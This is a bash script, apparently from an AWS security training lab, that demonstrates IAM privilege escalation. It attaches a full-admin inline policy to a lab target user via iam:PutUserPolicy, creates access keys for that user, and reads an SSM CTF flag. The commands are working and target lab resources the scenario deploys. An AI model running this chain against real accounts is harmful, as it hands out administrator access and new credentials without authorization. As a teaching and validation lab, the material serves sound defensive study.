#!/bin/bash

# Demo script for iam:PutUserPolicy + iam:CreateAccessKey privilege escalation
# This scenario demonstrates how a user with PutUserPolicy and CreateAccessKey
# permissions on another user can escalate to admin access


# Disable AWS CLI paging
export AWS_PAGER=""

# Colors for output
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
NC='\033[0m' # No Color

# Dim color for command display
DIM='\033[2m'
CYAN='\033[0;36m'

# Track attack commands for summary
ATTACK_COMMANDS=()

# Display a command before executing it
show_cmd() {
    local identity="$1"; shift
    echo -e "${DIM}[${identity}] \$ $*${NC}"
}

# Display AND record an attack command
show_attack_cmd() {
    local identity="$1"; shift
    echo -e "\n${CYAN}[${identity}] \$ $*${NC}"
    ATTACK_COMMANDS+=("$*")
}

# Configuration
STARTING_USER="pl-prod-iam-018-to-admin-starting-user"
TARGET_USER="pl-prod-iam-018-to-admin-target-user"
ADMIN_POLICY_NAME="admin-escalation"

echo -e "${GREEN}========================================${NC}"
echo -e "${GREEN}IAM PutUserPolicy + CreateAccessKey Privilege Escalation Demo${NC}"
echo -e "${GREEN}========================================${NC}\n"

# Step 1: Retrieve credentials and region from Terraform grouped outputs
echo -e "${YELLOW}Step 1: Retrieving scenario configuration from Terraform${NC}"
cd ../../../../../../..  # Navigate to root of terraform project

# Get the module output using the grouped output pattern
MODULE_OUTPUT=$(terraform output -json 2>/dev/null | jq -r '.single_account_privesc_one_hop_to_admin_iam_018_iam_putuserpolicy_iam_createaccesskey.value // empty')

if [ -z "$MODULE_OUTPUT" ]; then
    echo -e "${RED}Error: Could not find terraform output${NC}"
    echo "Make sure you've deployed this scenario with: terraform apply"
    exit 1
fi

# Extract credentials from the grouped output
STARTING_ACCESS_KEY_ID=$(echo "$MODULE_OUTPUT" | jq -r '.starting_user_access_key_id')
STARTING_SECRET_ACCESS_KEY=$(echo "$MODULE_OUTPUT" | jq -r '.starting_user_secret_access_key')
TARGET_USER_NAME=$(echo "$MODULE_OUTPUT" | jq -r '.target_user_name')

if [ "$STARTING_ACCESS_KEY_ID" == "null" ] || [ -z "$STARTING_ACCESS_KEY_ID" ]; then
    echo -e "${RED}Error: Could not extract credentials from terraform output${NC}"
    exit 1
fi

# Extract readonly credentials for observation/polling steps
READONLY_ACCESS_KEY=$(terraform output -raw prod_readonly_user_access_key_id 2>/dev/null)
READONLY_SECRET_KEY=$(terraform output -raw prod_readonly_user_secret_access_key 2>/dev/null)

if [ -z "$READONLY_ACCESS_KEY" ] || [ "$READONLY_ACCESS_KEY" == "null" ]; then
    echo -e "${RED}Error: Could not find readonly credentials in terraform output${NC}"
    exit 1
fi

# Get region
AWS_REGION=$(terraform output -raw aws_region 2>/dev/null || echo "")

if [ -z "$AWS_REGION" ]; then
    echo -e "${YELLOW}Warning: Could not retrieve region from Terraform, defaulting to us-east-1${NC}"
    AWS_REGION="us-east-1"
fi

echo "Retrieved access key for: $STARTING_USER"
echo "Access Key ID: ${STARTING_ACCESS_KEY_ID:0:10}..."
echo "ReadOnly Key ID: ${READONLY_ACCESS_KEY:0:10}..."
echo "Target user: $TARGET_USER_NAME"
echo "Region: $AWS_REGION"
echo -e "${GREEN}✓ Retrieved configuration from Terraform${NC}\n"

# Navigate back to scenario directory
cd - > /dev/null

# Credential switching helpers
use_starting_creds() {
    export AWS_ACCESS_KEY_ID="$STARTING_ACCESS_KEY_ID"
    export AWS_SECRET_ACCESS_KEY="$STARTING_SECRET_ACCESS_KEY"
    unset AWS_SESSION_TOKEN
}
use_readonly_creds() {
    export AWS_ACCESS_KEY_ID="$READONLY_ACCESS_KEY"
    export AWS_SECRET_ACCESS_KEY="$READONLY_SECRET_KEY"
    unset AWS_SESSION_TOKEN
}

# Source demo permissions library for validation restriction
SCRIPT_DIR="$(cd "$(dirname "$0")" && pwd)"
source "$SCRIPT_DIR/../../../../../../../scripts/lib/demo_permissions.sh"

# Restrict helpful permissions during validation run
restrict_helpful_permissions "$SCRIPT_DIR/scenario.yaml"
setup_demo_restriction_trap "$SCRIPT_DIR/scenario.yaml"

# [EXPLOIT] Step 2: Verify starting user identity
echo -e "${YELLOW}Step 2: Verifying starting user credentials${NC}"
use_starting_creds
export AWS_REGION=$AWS_REGION
export AWS_DEFAULT_REGION="$AWS_REGION"

echo "Using region: $AWS_REGION"

# Verify starting user identity
show_cmd "Attacker" "aws sts get-caller-identity --query 'Arn' --output text"
CURRENT_USER=$(aws sts get-caller-identity --query 'Arn' --output text)
echo "Current identity: $CURRENT_USER"

if [[ ! $CURRENT_USER == *"$STARTING_USER"* ]]; then
    echo -e "${RED}Error: Not running as $STARTING_USER${NC}"
    exit 1
fi
echo -e "${GREEN}✓ Verified starting user identity${NC}\n"

# [OBSERVATION] Step 3: Get account ID
echo -e "${YELLOW}Step 3: Getting account ID${NC}"
use_readonly_creds
show_cmd "ReadOnly" "aws sts get-caller-identity --query 'Account' --output text"
ACCOUNT_ID=$(aws sts get-caller-identity --query 'Account' --output text)
echo "Account ID: $ACCOUNT_ID"
echo -e "${GREEN}✓ Retrieved account ID${NC}\n"

# [EXPLOIT] Step 4: Confirm starting principal cannot read the SSM flag
# Negative test: the starting principal has no ssm:GetParameter. This replaces
# the old iam list-users check, which no longer fails once the
# situational-awareness recon baseline (iam:ListUsers) is attached.
echo -e "${YELLOW}Step 4: Confirming starting principal cannot read SSM flag (expect AccessDenied)${NC}"
FLAG_PARAM_NAME="/pathfinding-labs/flags/iam-018-to-admin"
use_starting_creds
show_cmd "Attacker" "aws ssm get-parameter --name $FLAG_PARAM_NAME --region $AWS_REGION"
PROVE_CANT_OUTPUT=$(aws ssm get-parameter --name "$FLAG_PARAM_NAME" --region "$AWS_REGION" 2>&1 || true)
echo "$PROVE_CANT_OUTPUT"
if echo "$PROVE_CANT_OUTPUT" | grep -q "AccessDenied\|is not authorized"; then
    echo -e "${GREEN}✓ Confirmed: Cannot read the CTF flag without escalating (as expected)${NC}"
else
    echo -e "${RED}ERROR: Starting principal read the SSM flag without escalating.${NC}"
    echo -e "${RED}Remove ssm:GetParameter from the starting principal's Terraform IAM policy.${NC}"
    exit 1
fi
echo ""

# [OBSERVATION] Step 5: Verify target user's current permissions
echo -e "${YELLOW}Step 5: Checking target user's current permissions${NC}"
use_readonly_creds
echo "Getting target user details: $TARGET_USER_NAME"
show_cmd "ReadOnly" "aws iam get-user --user-name $TARGET_USER_NAME --query 'User.[UserName,Arn]' --output table"
aws iam get-user --user-name $TARGET_USER_NAME --query 'User.[UserName,Arn]' --output table

echo "Listing target user's current inline policies:"
show_cmd "ReadOnly" "aws iam list-user-policies --user-name $TARGET_USER_NAME --query 'PolicyNames' --output text"
CURRENT_POLICIES=$(aws iam list-user-policies --user-name $TARGET_USER_NAME --query 'PolicyNames' --output text)
echo "Current policies: $CURRENT_POLICIES"
echo -e "${GREEN}✓ Target user has limited permissions${NC}\n"

# [EXPLOIT] Step 6: Add admin policy to target user
echo -e "${YELLOW}Step 6: Adding admin inline policy to target user${NC}"
use_starting_creds
echo "This is the privilege escalation vector..."
echo "Creating temporary admin policy document..."

# Create temporary policy file
POLICY_FILE="/tmp/admin-escalation-policy.json"
cat > $POLICY_FILE <<EOF
{
  "Version": "2012-10-17",
  "Statement": [
    {
      "Effect": "Allow",
      "Action": "*",
      "Resource": "*"
    }
  ]
}
EOF

echo "Adding admin policy '$ADMIN_POLICY_NAME' to user $TARGET_USER_NAME"
show_attack_cmd "Attacker" "aws iam put-user-policy --user-name $TARGET_USER_NAME --policy-name $ADMIN_POLICY_NAME --policy-document file://$POLICY_FILE"
aws iam put-user-policy \
    --user-name $TARGET_USER_NAME \
    --policy-name $ADMIN_POLICY_NAME \
    --policy-document file://$POLICY_FILE

echo -e "${GREEN}✓ Successfully added admin policy to target user${NC}\n"

# Wait for policy to propagate
echo -e "${YELLOW}Waiting 15 seconds for IAM policy to propagate...${NC}"
sleep 15
echo -e "${GREEN}✓ Policy propagated${NC}\n"

# [EXPLOIT] Step 7: Create access keys for target user
echo -e "${YELLOW}Step 7: Creating access keys for target user${NC}"
use_starting_creds
echo "Creating access keys for: $TARGET_USER_NAME"

show_attack_cmd "Attacker" "aws iam create-access-key --user-name $TARGET_USER_NAME --output json"
KEY_OUTPUT=$(aws iam create-access-key --user-name $TARGET_USER_NAME --output json)
if [ $? -ne 0 ]; then
    echo -e "${RED}Error: Failed to create access key (iam:CreateAccessKey denied)${NC}"
    exit 1
fi
NEW_ACCESS_KEY=$(echo $KEY_OUTPUT | jq -r '.AccessKey.AccessKeyId')
NEW_SECRET_KEY=$(echo $KEY_OUTPUT | jq -r '.AccessKey.SecretAccessKey')

if [ -z "$NEW_ACCESS_KEY" ] || [ "$NEW_ACCESS_KEY" == "null" ]; then
    echo -e "${RED}Error: Failed to extract access key from response${NC}"
    exit 1
fi
echo "Created access key: $NEW_ACCESS_KEY"
echo -e "${GREEN}✓ Successfully created access keys${NC}\n"

# Wait for keys to initialize
echo -e "${YELLOW}Waiting 15 seconds for access keys to initialize...${NC}"
sleep 15
echo -e "${GREEN}✓ Keys initialized${NC}\n"

# [EXPLOIT] Step 8: Switch to target user credentials
echo -e "${YELLOW}Step 8: Switching to target user credentials${NC}"
unset AWS_SESSION_TOKEN
export AWS_ACCESS_KEY_ID="$NEW_ACCESS_KEY"
export AWS_SECRET_ACCESS_KEY="$NEW_SECRET_KEY"
export AWS_REGION=$AWS_REGION
export AWS_DEFAULT_REGION="$AWS_REGION"

# Verify new identity
show_cmd "Attacker" "aws sts get-caller-identity --query 'Arn' --output text"
TARGET_IDENTITY=$(aws sts get-caller-identity --query 'Arn' --output text)
echo "New identity: $TARGET_IDENTITY"
echo -e "${GREEN}✓ Now using target user credentials${NC}\n"

# [EXPLOIT] Step 9: Escalation is proven by the CTF flag capture step below
echo -e "${YELLOW}Step 9: Escalation will be verified by capturing the CTF flag${NC}"
echo ""

# [EXPLOIT] Step 10: Capture CTF flag from SSM Parameter Store
# The target user now has an inline policy granting AdministratorAccess, which includes
# ssm:GetParameter. Use the target user credentials (still active) to read the flag.
echo -e "${YELLOW}Step 10: Capturing CTF flag from SSM Parameter Store${NC}"
FLAG_PARAM_NAME="/pathfinding-labs/flags/iam-018-to-admin"
show_attack_cmd "Attacker (target user, now admin)" "aws ssm get-parameter --name $FLAG_PARAM_NAME --query 'Parameter.Value' --output text"
FLAG_VALUE=$(aws ssm get-parameter --region "$AWS_REGION" --name "$FLAG_PARAM_NAME" --query 'Parameter.Value' --output text 2>/dev/null)

if [ -n "$FLAG_VALUE" ] && [ "$FLAG_VALUE" != "None" ]; then
    echo -e "${GREEN}✓ Flag captured: ${FLAG_VALUE}${NC}"
else
    echo -e "${RED}✗ Failed to read flag from $FLAG_PARAM_NAME${NC}"
    exit 1
fi
echo ""

# Restore helpful permissions for manual exploration
restore_helpful_permissions "$SCRIPT_DIR/scenario.yaml"

# Final summary
echo -e "\n${GREEN}========================================${NC}"
echo -e "${GREEN}✅ CTF FLAG CAPTURED!${NC}"
echo -e "${GREEN}========================================${NC}"
echo -e "\n${YELLOW}Attack Summary:${NC}"
echo "1. Started as: $STARTING_USER"
echo "2. Added admin inline policy to: $TARGET_USER_NAME"
echo "3. Created access keys for: $TARGET_USER_NAME"
echo "4. Authenticated as: $TARGET_USER_NAME"
echo "5. Achieved: Administrator access"
echo "6. Captured CTF flag from SSM Parameter Store: $FLAG_VALUE"

echo -e "\n${YELLOW}Attack Path:${NC}"
echo "  $STARTING_USER → (PutUserPolicy) → $TARGET_USER_NAME → (CreateAccessKey) → Authenticate as $TARGET_USER_NAME → Admin → (ssm:GetParameter) → CTF Flag"

if [ ${#ATTACK_COMMANDS[@]} -gt 0 ]; then
    echo -e "\n${YELLOW}Attack Commands:${NC}"
    for cmd in "${ATTACK_COMMANDS[@]}"; do
        echo -e "  ${CYAN}\$ ${cmd}${NC}"
    done
fi

echo -e "\n${YELLOW}Attack Artifacts:${NC}"
echo "- Admin inline policy '$ADMIN_POLICY_NAME' on $TARGET_USER_NAME"
echo "- Access key: $NEW_ACCESS_KEY"
echo "- Temporary policy file: $POLICY_FILE"

echo -e "\n${RED}⚠ Warning: Target user now has administrative permissions${NC}"
echo -e "${YELLOW}To clean up and restore the original state:${NC}"
echo "  run plabs cleanup or use the plabs TUI/CLI"
echo ""

# Mark demo as active for plabs tracking
touch "$(dirname "$0")/.demo_active"
